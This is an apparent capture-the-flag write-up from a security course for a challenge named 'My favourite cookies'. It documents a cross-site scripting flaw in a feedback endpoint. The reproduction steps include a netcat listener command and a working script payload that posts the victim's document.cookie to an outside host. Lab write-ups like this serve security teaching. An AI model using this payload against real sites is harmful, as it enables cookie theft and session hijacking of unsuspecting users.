# Challenge `My favourite cookies` writeup

- Vulnerability: Cross-Site Scripting (XSS)
- Where: `/submit_feedback` endpoint
- Impact: Allows an attacker to steal cookies by injecting malicious JavaScript code
- NOTE: The attacker can use the injected script to read and exfiltrate cookies. Using the previous `/?search=` endpoint in the URL.

## Steps to reproduce

1. ssh into *nexus.rnl.tecnico.ulisboa.pt*
2. ``nc -vv -l -p 37233``
3. Insert the following html code in the *Link* field
```html
http://ssof2425.challenges.pedroadao.me:23251/?search=<script>fetch('http://nexus.rnl.tecnico.ulisboa.pt:37233/', {method: 'POST', body: document.cookie});</script>
```
4. Click *Submit*
5. The cookie will be displayed in the terminal in the ssh session
